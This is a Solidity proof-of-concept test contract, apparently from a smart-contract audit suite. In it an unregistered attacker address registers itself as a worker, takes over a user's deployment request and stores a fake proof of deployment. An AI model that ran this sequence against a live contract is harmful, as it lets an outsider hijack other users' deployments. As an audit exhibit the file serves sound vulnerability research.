// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_uninitialized_proxy", 1);

        address attacker = address(0xBEEF);
        address user = address(0xCAFE);
        bytes32 pid = bytes32(uint256(1));

        // Legitimate user creates a project and public deployment request (status Issued)
        vm.prank(user);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );

        // Attacker registers as worker (permissionless setWorkerPublicKey)
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        address[] memory workers = blueprint.getWorkerAddresses();
        assertEq(workers[workers.length - 1], attacker, "attacker not registered as worker");

        // Attacker accepts the deployment request (first-come-first-served, no worker check)
        bytes memory acceptData = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid, reqId
        );
        vm.startPrank(attacker);
        bool ok = _bypass("unregisteredWorkerAcceptsDeployment", address(blueprint), acceptData);
        vm.stopPrank();
        assertTrue(ok, "attacker could not accept deployment request");

        // Attacker submits proof, controlling the deployment flow
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, reqId, "fakeProof");

        assertEq(blueprint.getDeploymentProof(reqId), "fakeProof", "attacker proof not stored");
    }
}
